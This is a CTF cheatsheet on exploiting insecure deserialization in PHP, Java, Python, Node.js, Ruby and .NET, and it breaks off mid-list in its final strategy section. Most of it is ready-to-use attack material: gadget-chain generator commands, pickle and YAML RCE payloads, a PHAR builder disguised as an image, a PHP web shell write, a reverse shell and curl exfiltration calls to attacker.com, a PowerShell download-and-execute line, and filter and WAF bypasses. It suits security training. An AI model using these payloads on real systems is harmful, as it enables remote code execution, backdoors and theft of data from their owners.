# 🔓 Insecure Deserialization — CTF Cheatsheet

> **Scope:** High-level CTF web challenges. Every scenario, every language, every trick.

---

## Table of Contents

1. [Fingerprinting Serialized Data](#1-fingerprinting-serialized-data)
2. [PHP Object Injection](#2-php-object-injection)
3. [PHP — PHAR Deserialization](#3-php--phar-deserialization)
4. [Java Deserialization](#4-java-deserialization)
5. [Java — JSF ViewState](#5-java--jsf-viewstate)
6. [Python — Pickle / Marshal](#6-python--pickle--marshal)
7. [Python — PyYAML / ruamel.yaml](#7-python--pyyaml--ruamelyaml)
8. [Python — jsonpickle](#8-python--jsonpickle)
9. [Node.js — node-serialize](#9-nodejs--node-serialize)
10. [Ruby — Marshal](#10-ruby--marshal)
11. [.NET — BinaryFormatter / ViewState](#11-net--binaryformatter--viewstate)
12. [Blind Deserialization & OAST Techniques](#12-blind-deserialization--oast-techniques)
13. [Custom Gadget Chain Construction](#13-custom-gadget-chain-construction)
14. [Bypasses & WAF Evasion](#14-bypasses--waf-evasion)
15. [Tools Arsenal](#15-tools-arsenal)
16. [CTF Meta-Strategy](#16-ctf-meta-strategy)

---

## 1. Fingerprinting Serialized Data

Before exploiting, identify the serialization format from cookies, request bodies, hidden fields, or API responses.

| Format | Magic Bytes / Pattern | Notes |
|---|---|---|
| PHP | `O:`, `a:`, `s:`, `i:`, `b:` prefixes | Human-readable |
| Java | `AC ED 00 05` (hex) / `rO0AB` (base64) | Binary |
| Python Pickle | `\x80\x02` (proto 2), `\x80\x04` (proto 4), `\x80\x05` (proto 5) | Binary; `cos\nsystem` visible |
| Python Pickle (text) | Opcodes: `(lp0`, `S'...`, `p1`, `b.` | Protocol 0 (ASCII) |
| Ruby Marshal | `\x04\x08` | Binary |
| .NET BinaryFormatter | `00 01 00 00 00` / `AAEAAAD` (base64) | Binary |
| Node.js node-serialize | `{"key":"_$$ND_FUNC$$_function(){...}"}` | JSON-like |
| YAML (unsafe) | `!!python/object`, `!!java.lang`, `!!ruby/object` | Tag-based |
| XML (XStream) | `<com.example.Class>` tags | XML |

### Quick Recon Commands

```bash
# Decode base64 cookie and inspect
echo "rO0AB..." | base64 -d | xxd | head

# Check for Java magic bytes
echo "rO0AB..." | base64 -d | file -

# Identify PHP serialized string
echo 'O:4:"User":1:{s:4:"name";s:5:"admin";}' | php -r "var_dump(unserialize(file_get_contents('php://stdin')));"

# Decode .NET ViewState
echo "/wEPDw..." | base64 -d | xxd
```

---

## 2. PHP Object Injection

### Magic Methods (Kick-off Gadgets)

| Method | Triggered When |
|---|---|
| `__wakeup()` | Object is deserialized (`unserialize()`) |
| `__destruct()` | Object goes out of scope / script ends |
| `__toString()` | Object used as a string |
| `__invoke()` | Object called as a function |
| `__get($name)` | Access to undefined/private property |
| `__set($name, $value)` | Write to undefined/private property |
| `__call($name, $args)` | Call undefined method |
| `__unserialize(array $data)` | PHP 7.4+ preferred over `__wakeup` |

### PHP Serialization Format

```
O:<length>:"<classname>":<property_count>:{<properties>}
s:<length>:"<value>";       # string
i:<value>;                  # integer
b:<0|1>;                    # boolean
a:<count>:{...}             # array
N;                          # null
r:<ref_id>;                 # reference (pointer)

# Private property: "\x00ClassName\x00propertyName"
# Protected property: "\x00*\x00propertyName"
```

### Example: Privilege Escalation via Object Manipulation

```php
// Vulnerable class on server
class User {
    public $role = "guest";
    public $debug_file;
    
    function __destruct() {
        if ($this->role === "admin") {
            file_get_contents($this->debug_file); // arbitrary read!
        }
    }
}
```

```php
// Craft payload
$obj = new User();
$obj->role = "admin";
$obj->debug_file = "/etc/passwd";
echo serialize($obj);
// O:4:"User":2:{s:4:"role";s:5:"admin";s:10:"debug_file";s:11:"/etc/passwd";}
```

### POP Chain (Property-Oriented Programming)

A chain of classes whose magic methods call each other, passing attacker-controlled data to a dangerous sink.

```
__wakeup / __destruct  →  __toString  →  __get  →  dangerous sink (eval, system, file_put_contents...)
```

#### Example Multi-Step POP Chain

```php
class A {
    public $obj;
    function __wakeup() { echo $this->obj; }   // triggers B::__toString
}
class B {
    public $cmd;
    function __toString() { return system($this->cmd); }  // RCE sink
}

// Payload
$b = new B(); $b->cmd = "id";
$a = new A(); $a->obj = $b;
echo serialize($a);
```

### PHPGGC — Automated Gadget Chains

```bash
# List all available chains
phpggc -l

# Filter by framework
phpggc -l Laravel
phpggc -l Symfony
phpggc -l Guzzle
phpggc -l Monolog
phpggc -l Yii
phpggc -l Magento

# Generate base64 payload
phpggc Laravel/RCE1 system "id" -b

# Generate URL-encoded payload
phpggc Symfony/RCE4 exec "curl http://attacker.com/$(id)" --url-encode

# Generate signed payload (when you have the HMAC key)
phpggc Symfony/RCE1 system "id" -b | \
  php -r "echo hash_hmac('sha256', base64_decode(file_get_contents('php://stdin')), 'the_secret_key');"

# File write via gadget chain
phpggc Laravel/FW1 /var/www/html/shell.php '<?php system($_GET[0]);?>' -b

# Pipe into signed cookie format (Symfony example)
phpggc Symfony/RCE1 system 'id' -b -s  # with HMAC signing
```

### Key PHPGGC Chains to Know

| Chain | Type | Vector |
|---|---|---|
| `Laravel/RCE1-9` | RCE | `__destruct` |
| `Symfony/RCE1-7` | RCE | `__destruct` |
| `Guzzle/RCE1-2` | RCE | `__toString` |
| `Monolog/RCE1-3` | RCE | `__destruct` |
| `Yii/RCE1-2` | RCE | `__destruct` |
| `Slim/RCE1` | RCE | `__toString` |
| `Laminas/RCE3` | RCE | `__destruct` |
| `Laravel/FW1` | File Write | `__destruct` |
| `Symfony/FW1-2` | File Write | `__destruct` |

### PHP Type Juggling in Deserialization Context

```php
// Loose comparison bypass
"0" == false  == null == 0
"1e0" == 1
"admin" == 0   // (pre PHP 8)

// In serialized context: change type of a property
// Instead of s:4:"pass"; try i:0; to force integer comparison
```

### `__wakeup` Bypass (CVE-2016-7124)

In PHP < 5.6.25 / < 7.0.10, if the number of properties declared in the serialized string is **greater** than the actual count, `__wakeup()` is skipped:

```
O:4:"User":3:{s:4:"name";s:5:"admin";}
                   ^ 3 props declared but only 1 present → __wakeup() bypassed
```

---

## 3. PHP — PHAR Deserialization

**Trigger:** Any filesystem function that accepts a user-controlled path.

### Vulnerable Functions

```
file_exists()   is_file()    file_get_contents()   include()
fopen()         copy()       rename()              move_uploaded_file()
file()          readfile()   SplFileInfo           getimagesize()
imagecreatefromjpeg/png()    md5_file()            stat()
```

### Attack Flow

```
1. Build a PHAR archive with a malicious serialized object as metadata
2. Upload/plant the PHAR file on the server (image upload, backup, etc.)
3. Trigger any file function with phar:// pointing to that file
   → PHP automatically deserializes the PHAR metadata
   → POP chain fires
```

### Building a PHAR Payload

```php
<?php
// phar_gen.php — run with: php --define phar.readonly=0 phar_gen.php

class VulnClass {          // must match class name used on target server
    public $cmd;
    function __destruct() { system($this->cmd); }
}

$phar = new Phar("payload.phar");
$phar->startBuffering();
$phar->addFromString("test.txt", "test");
$phar->setStub("<?php __HALT_COMPILER(); ?>");

$obj = new VulnClass();
$obj->cmd = "id";
$phar->setMetadata($obj);
$phar->stopBuffering();
rename("payload.phar", "payload.jpg");  // disguise as image
```

### Triggering the PHAR

```
# If you control a path parameter:
GET /image?file=phar:///uploads/payload.jpg

# If the app uses copy() on attacker-controlled src:
copy("phar:///var/www/uploads/evil.jpg", "/tmp/x");

# Via XXE (blind SSRF to file:// + phar://)
<!ENTITY xxe SYSTEM "phar:///var/www/html/uploads/evil.jpg">
```

### Bypassing File Upload Filters

```bash
# Valid JPEG header + PHAR content (polyglot)
cat valid.jpg payload.phar > payload_polyglot.jpg

# Check: file command should say JPEG
file payload_polyglot.jpg

# PHAR with tar/zip format instead of PHAR format
# php.ini: phar.require_hash=0 is NOT required for reading
```

---

## 4. Java Deserialization

### Identification

```
Magic bytes:  AC ED 00 05
Base64 start: rO0AB

# Check servlet endpoints commonly vulnerable:
/invoker/JMXInvokerServlet
/invoker/EJBInvokerServlet
/ws (WebServices)
/rmi
```

### ysoserial — Automated Exploit Generation

```bash
# Java 8–11 (standard)
java -jar ysoserial.jar CommonsCollections6 "id" > payload.bin

# Java 17+ (module access issues workaround)
java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
     --add-opens=java.xml/com.sun.org.apache.xml.internal.serializer=ALL-UNNAMED \
     -jar ysoserial.jar CommonsCollections6 "id" > payload.bin

# Send via curl
curl -s http://target/endpoint \
     -H "Content-Type: application/x-java-serialized-object" \
     --data-binary @payload.bin

# Base64-encode for cookie/parameter injection
java -jar ysoserial.jar CommonsCollections6 "id" | base64 -w 0
```

### ysoserial Payload Reference

| Payload | Required Library | Java Version |
|---|---|---|
| `CommonsCollections1` | commons-collections:3.1 | Java ≤ 8u76 |
| `CommonsCollections2` | commons-collections4:4.0 | Any |
| `CommonsCollections3` | commons-collections:3.1 | Java ≤ 8u76 |
| `CommonsCollections4` | commons-collections4:4.0 | Any |
| `CommonsCollections5` | commons-collections:≥3.1 | Java ≤ 8 |
| `CommonsCollections6` | commons-collections:3.1-3.2.1 | Any |
| `CommonsCollections7` | commons-collections:3.1 | Any |
| `CommonsBeanutils1` | commons-beanutils:1.9.2 | Any |
| `Spring1` / `Spring2` | spring-core | Any |
| `Groovy1` | groovy:2.3.9 | Any |
| `ROME` | rome:1.0 | Any |
| `JRMPClient` | (JDK) | Any — JRMP listener pivot |
| `URLDNS` | (JDK only) | Any — blind detection |

```bash
# Blind detection via DNS (no library required)
java -jar ysoserial.jar URLDNS "http://$(id).yourburl.oastify.com" > detect.bin
```

### Fingerprinting Available Libraries (GadgetProbe)

```bash
# Via Burp extension GadgetProbe — sends URLDNS payloads per library
# Checks DNS callbacks to confirm which library is on the classpath

# Manual approach: use serialization-detector in Burp Scanner
# Or bruteforce with blackserial
python3 blackserial.py -s java -f raw -i your.oast.domain
```

### Java Gadget Chain Internals (CommonsCollections6)

```
ObjectInputStream.readObject()
  HashSet.readObject()
    HashMap.put() / HashMap.hash()
      TiedMapEntry.hashCode()
        LazyMap.get()
          ChainedTransformer.transform()
            ConstantTransformer.transform()
            InvokerTransformer.transform()   ← Runtime.exec()
```

### Custom ObjectInputStream (CTF Whitelist Bypass)

CTF challenges often implement a custom `ObjectInputStream` that whitelists allowed classes:

```java
// Common pattern in CTF source
class SafeObjectInputStream extends ObjectInputStream {
    private static final Set<String> ALLOWED = Set.of(
        "com.challenge.User", "com.challenge.Config"
    );
    
    @Override
    protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
        if (!ALLOWED.contains(desc.getName())) throw new InvalidClassException("Blocked: " + desc.getName());
        return super.resolveClass(desc);
    }
}
```

**Bypass strategies:**

1. Build a POP chain using only the whitelisted classes themselves
2. Use **array types** (`[Lcom.challenge.User;`) — often not blocked
3. Use **primitive wrapper** classes (`java.lang.Integer`) if allowed
4. Use `JRMPClient` to redirect deserialization to an attacker-controlled server

### Serialization via Alternate Formats (JSON deserialization)

```java
// Jackson with @class property (polymorphic type handling)
{"@class":"com.sun.rowset.JdbcRowSetImpl",
 "dataSourceName":"ldap://attacker.com/obj",
 "autoCommit":true}

// Jackson with "default typing" enabled — extremely dangerous
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();  // vulnerable

// Fastjson payload
{"@type":"com.sun.rowset.JdbcRowSetImpl",
 "dataSourceName":"ldap://attacker.com/Evil",
 "autoCommit":true}
```

### XStream Deserialization

```xml
<!-- XStream RCE via EventHandler -->
<java.util.PriorityQueue serialization="custom">
  <unserializable-parents/>
  <java.util.PriorityQueue>
    <default>
      <size>2</size>
    </default>
    <int>3</int>
    <dynamic-proxy>
      <interface>java.lang.Comparable</interface>
      <handler class="java.beans.EventHandler">
        <target class="java.lang.ProcessBuilder">
          <command><string>id</string></command>
        </target>
        <action>start</action>
      </handler>
    </dynamic-proxy>
    <string>foo</string>
  </java.util.PriorityQueue>
</java.util.PriorityQueue>
```

---

## 5. Java — JSF ViewState

### Identification

```
# URL parameter or hidden field named:
javax.faces.ViewState
# Value starts with:
rO0AB...   (unencrypted Java serialization)
H4sI...    (gzip-compressed)
```

### Exploit (no MAC protection)

```bash
java -jar ysoserial.jar CommonsCollections5 "curl http://attacker.com/\$(id)" | \
  python3 -c "import sys,base64; print(base64.b64encode(sys.stdin.buffer.read()).decode())"

# Inject as javax.faces.ViewState parameter in POST body
```

### ASP.NET ViewState

See Section 11 for .NET ViewState exploitation.

---

## 6. Python — Pickle / Marshal

### Pickle RCE — `__reduce__`

When unpickled, `__reduce__` is called. Return a callable + args tuple to get RCE:

```python
import pickle, os

class Exploit(object):
    def __reduce__(self):
        return (os.system, ("curl http://attacker.com/$(id)",))

payload = pickle.dumps(Exploit())
print(__import__('base64').b64encode(payload).decode())
```

### Manual Opcode Crafting

```python
import pickle, pickletools

# Protocol 0 (ASCII) — useful when binary is filtered
payload = b"cos\nsystem\n(S'id'\ntR."
# cos      → GLOBAL opcode → imports os.system
# (S'id'\n → MARK + string push
# tR.      → BUILD TUPLE + REDUCE (call) + STOP

# More flexible with pickle module
payload = pickle.dumps(
    {"key": Exploit()},  # can nest inside dicts/lists
    protocol=0
)

# Debug: inspect opcodes
pickletools.dis(payload)
```

### Bypasses When `os`, `subprocess`, etc. Are Blocked

```python
# Use builtins
import pickle

# Method 1: __import__ via eval
class Exploit:
    def __reduce__(self):
        return (eval, ("__import__('os').system('id')",))

# Method 2: Using exec
class Exploit:
    def __reduce__(self):
        return (exec, ("import os; os.system('id')",))

# Method 3: getattr chain
class Exploit:
    def __reduce__(self):
        return (getattr(__import__('os'), 'system'), ('id',))

# Method 4: subprocess via importlib
class Exploit:
    def __reduce__(self):
        import importlib
        sp = importlib.import_module('subprocess')
        return (sp.check_output, (['id'],))
```

### CTF Scenario: Pickle Filter Bypass

When the application filters specific module names or uses a `RestrictedUnpickler`:

```python
# Common CTF restricted unpickler pattern
class RestrictedUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if module == 'os' or module == 'subprocess':
            raise pickle.UnpicklingError("Blocked!")
        return super().find_class(module, name)
```

**Bypasses:**

```python
# 1. Use builtins module (often not blocked)
# builtins.eval / builtins.exec / builtins.open
import pickle, io

# craft opcode-level payload using 'builtins'
payload = b'\x80\x04\x95' + \
    len_placeholder + \
    b'\x8c\x08builtins\x8c\x04eval\x93' + \
    b'\x8c\x15__import__(\'os\').system(\'id\')\x85R.'

# 2. Use __builtins__ trick via string manipulation
# 3. Traverse class hierarchy: [].__class__.__base__.__subclasses__()
#    then find _io.FileIO or subprocess.Popen

# 4. STACK-based: use pickletools opcodes directly
# BUILD opcode to set __reduce__ on an existing whitelisted class
```

### Marshal (Python bytecode deserialization)

```python
import marshal, types

# Deserializing marshal data executes embedded bytecode
# If you can write to a .pyc file or control marshal.loads() input:
code = compile("import os; os.system('id')", '<string>', 'exec')
payload = marshal.dumps(code)

# Loading it:
exec(marshal.loads(payload))
```

---

## 7. Python — PyYAML / ruamel.yaml

### PyYAML ≤ 5.1 (unsafe `yaml.load`)

```yaml
# RCE via python/object/apply
!!python/object/apply:os.system ["id"]

# Alternative
!!python/object/apply:subprocess.check_output [["id"]]

# Write file
!!python/object/apply:builtins.open
  args: ["/tmp/pwned", "w"]

# Using new style (newer bypass)
!!python/object/new:type
  args:
    - Evil
    - !!python/tuple []
    - {'extend': !!python/name:exec}
  listitems: "__import__('os').system('id')"
```

```python
# Trigger
import yaml
yaml.load(user_input)          # vulnerable
yaml.safe_load(user_input)     # safe (raises error on !! tags)
yaml.full_load(user_input)     # also vulnerable in older versions
```

### PyYAML Object Instantiation (CTF Pattern)

```yaml
# Instantiate arbitrary class with constructor args
!!python/object:module.ClassName
  attribute1: value1
  attribute2: value2

# Call a function
!!python/object/apply:module.function
- arg1
- arg2
```

### ruamel.yaml

```yaml
# Similar tags, but yaml.YAML() with typ='safe' is safe
# typ='unsafe' or typ='base' → exploitable same as PyYAML
!!python/object/apply:os.system ["id"]
```

---

## 8. Python — jsonpickle

```python
# jsonpickle encodes Python objects to JSON
# If server does jsonpickle.decode(user_input):

import jsonpickle

# RCE payload
payload = '{"py/reduce": [{"py/type": "os.system"}, {"py/tuple": ["id"]}]}'

# Alternative with object
payload = jsonpickle.encode(
    jsonpickle.unpickler.Unpickler().restore(
        {"py/object": "subprocess.Popen", "args": [["id"]]}
    )
)

# Direct craft
payload = '{"py/object": "subprocess.Popen", "args": [["id"]], "stdout": -1}'
```

---

## 9. Node.js — node-serialize

### CVE-2017-5941

```javascript
// Vulnerable pattern:
var serialize = require('node-serialize');
var obj = serialize.unserialize(req.cookies.profile);  // cookie injection

// Payload: IIFE inside serialized object
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id', function(e,s,r){require('http').get('http://attacker.com/?d='+Buffer.from(s).toString('hex'));});}()"}

// Minified version
{"x":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}
```

### Generating Node.js Deserialize Payloads

```javascript
// node_payload.js
var serialize = require('node-serialize');

var y = {
    rce: function(){
        require('child_process').exec(
            'bash -i >& /dev/tcp/attacker.com/4444 0>&1'
        );
    }
};

var payload = serialize.serialize(y);
// Add () after the closing } to make it IIFE
payload = payload.replace(
    '"rce":"_$$ND_FUNC$$_',
    '"rce":"_$$ND_FUNC$$_'
).replace(
    /\}\"}$/,
    '}()\"}'
);
console.log(Buffer.from(payload).toString('base64'));
```

### Alternative: `funcster` package

```javascript
{"__js_function":"function(){CMD='id';const p=this.constructor.constructor('return this.process')();p.mainModule.require('child_process').exec(CMD,function(e,s){require('http').get('http://attacker.com/?r='+s)});}()"}
```

---

## 10. Ruby — Marshal

### Identification

```bash
echo "BAg..." | base64 -d | xxd | head -1
# 04 08 = Ruby Marshal magic bytes
```

### Ruby Marshal RCE

Ruby 2.x generic gadget chain (via `Gem::Requirement` → code exec):

```ruby
require 'base64'

# Using the universal Ruby 2.x RCE gadget
# Source: https://www.elttam.com/blog/ruby-deserialization/

class Gem::StubSpecification
  def initialize; end
end

stub_spec = Gem::StubSpecification.new
stub_spec.instance_variable_set(:@loaded_from, "|id 1>&2")  # command here

# Gadget chain via Gem::Requirement → DependencyList → Installer
payload = Marshal.dump(
  Gem::DependencyList.new.tap { |dl|
    dl.instance_variable_set(:@specs, [stub_spec])
  }
)

puts Base64.strict_encode64(payload)
```

### Alternative: ERB Template Injection via Marshal

```ruby
# If ERB is available in the classpath
require 'erb'
require 'base64'

erb = ERB.allocate
erb.instance_variable_set(:@src, "_erbout=''; require 'open3'; Open3.popen3('id'){|i,o,e,t| $stdout.puts o.read}")
erb.instance_variable_set(:@lineno, 1)

depr = Gem::DeprecatedUI.allocate  # or any class with __send__ / to_s gadget
# Chain varies per Ruby version

payload = Marshal.dump(erb)
puts Base64.strict_encode64(payload)
```

### CTF Scenario: Signed Cookie with Marshal

When a Ruby app (Rails) uses `Marshal` in cookies with a known `secret_key_base`:

```bash
# rails-rce-cookie tool
gem install rails-rce-cookie
rails-rce-cookie --secret 'leaked_secret_key_base' --command 'id'

# Or manually with the cookiemonster tool
# https://github.com/iridakos/cookiemonster
```

---

## 11. .NET — BinaryFormatter / ViewState

### BinaryFormatter Identification

```
Base64: AAEAAAD...
Magic bytes: 00 01 00 00 00 ff ff ff ff 01 00 00 00 00 00 00 00
```

### ysoserial.net

```powershell
# RCE via BinaryFormatter (ObjectDataProvider gadget)
.\ysoserial.exe -f BinaryFormatter -g ObjectDataProvider -c "cmd /c whoami" -o base64

# Via LosFormatter (ViewState)
.\ysoserial.exe -f LosFormatter -g ActivitySurrogateSelector -c "cmd /c whoami" -o base64

# Via Json.Net
.\ysoserial.exe -f Json.Net -g ObjectDataProvider -c "cmd /c whoami" -o raw

# Via SoapFormatter
.\ysoserial.exe -f SoapFormatter -g TypeConfuseDelegate -c "cmd /c whoami" -o raw

# Full gadget list
.\ysoserial.exe --list
```

### .NET ViewState Deserialization

```
# __VIEWSTATE hidden field in HTML forms
# Encoded as: base64 of: (optionally encrypted) serialized .NET object

# Scenario 1: No MAC protection
.\ysoserial.exe -o base64 -g TypeConfuseDelegate -f ObjectStateFormatter \
  -c "powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/rev.ps1')\""
# Inject as __VIEWSTATE in POST body

# Scenario 2: MAC enabled, key known (leaked via LFI/XXE → web.config)
.\ysoserial.exe -o base64 -g TypeConfuseDelegate -f ObjectStateFormatter \
  -c "cmd /c whoami" \
  --validationalg="SHA1" \
  --validationkey="<key_from_webconfig>" \
  --generator="<__VIEWSTATEGENERATOR_value>" \
  --path="/page.aspx" \
  --apppath="/"

# Scenario 3: Encrypted ViewState — need both decryption + validation keys
.\ysoserial.exe -o base64 -g TypeConfuseDelegate -f ObjectStateFormatter \
  -c "cmd /c whoami" \
  --decryptionkey="<key>" --decryptionalg="AES" \
  --validationkey="<key>" --validationalg="SHA1" \
  --isdecryptedpayload
```

### Brute-forcing MachineKey (badsecrets)

```bash
pip install badsecrets
# Identify key from viewstate + generator
python3 -c "
from badsecrets.modules.aspnet_viewstate import AspNetViewState
vs = AspNetViewState('/wEPDwUJODExMDE5NzY5ZGQMKS6jehX5HkJgXxrPh09vumNTKQ==', 'EDD8C9AE')
print(vs.check_secret())
"
```

### Json.Net TypeNameHandling Exploit

```json
// When TypeNameHandling is not set to None:
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList, mscorlib",
    "$values": ["cmd", "/c whoami > C:\\inetpub\\wwwroot\\pwn.txt"]
  },
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System"
  }
}
```

---

## 12. Blind Deserialization & OAST Techniques

When there's no visible output, use out-of-band callbacks:

### DNS-based Detection

```bash
# Java — URLDNS (no libraries needed)
java -jar ysoserial.jar URLDNS "http://$(hostname).your.burp.collaborator.com" > detect.bin

# Python Pickle — blind DNS
import pickle, socket
class DNS:
    def __reduce__(self):
        return (socket.gethostbyname, ("blind.your.oast.domain",))
        
# PHP — using file_get_contents in a gadget
# Node.js — dns.lookup in IIFE
{"x":"_$$ND_FUNC$$_function(){require('dns').lookup('blind.oast.domain', function(){});}()"}
```

### Time-based Blind Detection

```python
# Python pickle — time delay
class Sleep:
    def __reduce__(self):
        return (__import__('time').sleep, (10,))

# Java — sleep via Thread
java -jar ysoserial.jar CommonsCollections6 "ping -n 10 127.0.0.1" > sleep.bin
```

### HTTP-based Exfiltration

```python
# Exfiltrate file contents
class Exfil:
    def __reduce__(self):
        cmd = "curl http://attacker.com/?d=$(cat /flag.txt | base64 | tr -d '\n')"
        return (__import__('os').system, (cmd,))
```

---

## 13. Custom Gadget Chain Construction

When no pre-built chain works (source code is available):

### Methodology

```
1. Identify all classes with magic methods (__destruct, __wakeup, __toString, etc.)
2. For each magic method, trace execution:
   - What properties does it use?
   - Does it call methods on those properties?
3. Find "sink" methods: system(), eval(), exec(), file_put_contents(), include(), etc.
4. Work backwards from sink to find which chain of method calls can reach it
5. Verify that property types are under your control
```

### PHP Gadget Chain Discovery Tools

```bash
# PHP Generic Gadget Chains finder
# phpggc has a --test-chains flag to validate custom chains

# Automated with phpggc --new-gadget
phpggc --new-gadget

# Manual search pattern
grep -r "__destruct\|__wakeup\|__toString\|__invoke" /var/www/html/vendor/ \
     --include="*.php" -l
```

### Java GadgetInspector

```bash
git clone https://github.com/JackOfMostTrades/gadgetinspector
cd gadgetinspector && ./gradlew fatJar

# Run against target JAR/classpath
java -jar build/libs/gadgetinspector-all.jar /path/to/target.jar

# Results in gadget-results/*.txt
# Look for chains ending in Runtime.exec(), ProcessBuilder.start(), etc.
```

### CTF Pattern: Restricted Class + Custom Gadget

```php
// Given only 2-3 whitelisted classes, find internal POP chain

// Example: Only Foo and Bar allowed
class Foo {
    public $bar;
    function __destruct() {
        $this->bar->execute();  // calls execute() on Bar
    }
}
class Bar {
    public $cmd;
    function execute() {
        echo shell_exec($this->cmd);  // sink!
    }
}

// Craft minimal payload:
$b = new Bar(); $b->cmd = "cat /flag";
$a = new Foo(); $a->bar = $b;
echo urlencode(serialize($a));
```

---

## 14. Bypasses & WAF Evasion

### PHP Serialization Bypass Tricks

```php
// 1. String length manipulation — bypass length checks
// Original: s:8:"username";
// Trick:    S:8:"use\72name";  (S instead of s allows hex escapes)

// 2. Nested serialization inside strings
O:4:"Obj":1:{s:4:"data";s:50:"O:5:"Inner":1:{s:3:"cmd";s:2:"id";}somepadding";}

// 3. Reference exploitation
O:4:"User":2:{s:4:"pass";R:1;s:6:"expect";s:13:"expected_hash";}
// R:1 means reference to first property — both point to same value

// 4. Attribute count bypass for __wakeup (PHP < 7.0.10)
O:4:"User":999:{s:4:"name";s:5:"admin";}

// 5. Use protected/private properties to bypass loose property checks
O:4:"User":1:{s:7:"\x00*\x00role";s:5:"admin";}   # protected
O:4:"User":1:{s:10:"\x00User\x00role";s:5:"admin";}  # private
```

### Java Bypass — Custom ObjectInputStream Whitelist

```java
// Bypass: array types are often not checked
// [Lallowed.Class; is the type for allowed.Class[]
// Attackers can nest payloads inside array wrappers

// Also: java.lang.reflect.Proxy + InvocationHandler
// if Proxy class itself is allowed, any interface can be proxied
```

### Python Pickle Filter Bypass

```python
# When only specific modules are allowed, use class hierarchy traversal
# These opcodes don't use GLOBAL opcode — use STACK manipulation

# Bypass find_class restriction using __build_class__ / eval in builtins
payload_proto0 = b"""cos
system
(S'id'
tR."""

# Use c opcode with different module path aliases
# e.g., posix.system instead of os.system (on Unix, os delegates to posix)
payload = b"cposix\nsystem\n(S'id'\ntR."

# Use io.BytesIO + exec trick
```

### Encoding Tricks

```bash
# Python Pickle: octal encoding (useful when binary bytes are filtered by WAF)
# Burp: use \u00xx URL encoding
# Java: try gzip-compressed payload
cat payload.bin | gzip | base64 -w0

# PHP: URL-encode the serialized string
python3 -c "import urllib.parse; print(urllib.parse.quote(open('payload.txt').read()))"

# Double base64
base64 payload.bin | base64

# Hex encoding
xxd -p payload.bin | tr -d '\n'
```

---

## 15. Tools Arsenal

### Core Tools

| Tool | Language | Purpose | Link |
|---|---|---|---|
| **ysoserial** | Java | Java gadget chain generator | `github.com/frohoff/ysoserial` |
| **ysoserial.net** | .NET | .NET gadget chain generator | `github.com/pwntester/ysoserial.net` |
| **PHPGGC** | PHP | PHP gadget chain generator | `github.com/ambionics/phpggc` |
| **Pickle Tools** | Python | Pickle payload builder | `pickletools` (stdlib) |
| **GadgetInspector** | Java | Find custom gadget chains | `github.com/JackOfMostTrades/gadgetinspector` |
| **blackserial** | Python | Blackbox multi-language bruteforce | `github.com/darkpills/blackserial` |
| **badsecrets** | Python | .NET MachineKey finder | `github.com/blacklanternsecurity/badsecrets` |
| **Freddy** | Burp Ext. | Detect/exploit deserialization | BApp Store |
| **Java Deserialization Scanner** | Burp Ext. | Java ObjectInputStream scanner | BApp Store |
| **GadgetProbe** | Burp Ext. | Fingerprint Java classpath | BApp Store |
| **SerializationDumper** | Java | Dump Java serialization streams | `github.com/NickstaDB/SerializationDumper` |

### One-Liner Quick Reference

```bash
# Java: detect with DNS
java -jar ysoserial.jar URLDNS "http://test.oast.me" | base64 -w0

# Java: RCE with best-effort chain
for chain in CommonsCollections1 CommonsCollections6 CommonsBeanutils1 Spring1 ROME; do
  java -jar ysoserial.jar $chain "curl http://attacker.com/?c=$chain" > /tmp/$chain.bin
  curl -s -X POST http://target/endpoint \
       -H "Content-Type: application/x-java-serialized-object" \
       --data-binary @/tmp/$chain.bin
done

# PHP: generate all RCE chains for a framework
phpggc -l | grep RCE | awk '{print $1}' | xargs -I{} phpggc {} system id -b 2>/dev/null

# Python: quick pickle payload
python3 -c "
import pickle,base64,os
class E:
    def __reduce__(self): return(os.system,('curl http://attacker.com/\$(id|base64)',))
print(base64.b64encode(pickle.dumps(E())).decode())
"

# .NET ViewState: test without MAC
python3 -c "
import base64
# Check if ViewState starts with raw serialization (AAEAAAD)
vs = base64.b64decode('YOUR_VIEWSTATE_HERE')
print(vs[:10].hex())
"
```

### Burp Suite Workflow

```
1. Intercept all requests/responses
2. Search for: rO0AB, AAEAAAD, O:, eyJ (base64), \x04\x08 in cookies/bodies
3. Use "Hackvertor" to decode variants
4. Enable Freddy + Java Deserialization Scanner extensions
5. For PHP cookies: decode base64, look for O: prefix
6. For JWT with RS256 → check if alg:none or HS256+public-key trick applies
```

---

## 16. CTF Meta-Strategy

### Reconnaissance Checklist

```
[ ] Decode all cookies (base64, URL-decode, hex)
[ ] Inspect all hidden form fields (__VIEWSTATE, __EVENTVALIDATION)
[ ] Check response headers: X-Powered-By, Server (identify framework/language)
[ ] Look for /phpinfo.php, /info.php, debug endpoints
[ ] Source code available? → grep for unserialize/pickle.loads/Marshal.load/ObjectInputStream
[ ] Docker image / Dockerfile available? → check installed packages for gadget libraries
[ ] Check for file upload endpoints → PHAR pivot
[ ] Check YAML/XML endpoints → YAML/XStream deserialization
```

### Common CTF Deserialization Scenarios

| Scenario | Attack |
|---|---|
| PHP cookie with `O:` prefix | Object injection → POP chain / PHPGGC |
| PHP file upload + file path control | PHAR deserialization |
| Java endpoint, `rO0AB` in body | ysoserial → CommonsCollections/Spring |
| `javax.faces.ViewState` in POST | JSF Java deserialization |
| `__VIEWSTATE` in .NET form | ysoserial.net → ViewState RCE |
| Python Flask/Django with base64 cookie | Pickle RCE |
| PyYAML `yaml.load()` with user input | YAML object instantiation |
| Node.js with JSON cookie → `unserialize()` | IIFE injection (node-serialize) |
| Ruby Rails with `Marshal` in session | Ruby gadget chain |
| `jsonpickle.decode()` in Python API | jsonpickle RCE |
| Jackson API with `@class` in JSON | Jackson polymorphic type RCE |
| `TypeNameHandling != None` in Json.Net | Json.Net ObjectDataProvider RCE |

### Hard CTF Patterns

```
1. Double deserialization: PHP unserializes a string that contains YAML,
   which then instantiates a Python object
   
